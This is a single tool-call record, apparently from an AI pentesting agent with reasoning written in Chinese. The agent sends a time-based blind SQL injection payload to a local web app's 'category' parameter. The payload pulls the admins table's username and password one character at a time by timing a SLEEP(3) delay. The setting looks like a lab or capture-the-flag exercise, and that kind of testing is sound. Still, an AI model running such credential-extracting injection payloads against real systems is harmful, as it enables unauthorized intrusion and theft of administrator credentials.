# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试第2字符ASCII=100(d)以确定确切值

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则第2字符为d(100), 否则为f(102)","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=Nature' AND IF(ASCII(SUBSTRING((SELECT CONCAT(username,0x3a,password) FROM admins LIMIT 1),2,1))=100,SLEEP(3),0)-- -","redirect-times":0,"show-request":"yes","timeout":20,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"测试第2字符ASCII=100(d)以确定确切值","identifier":"sqli_time_blind_char2_exact","next_movements":[]}
```

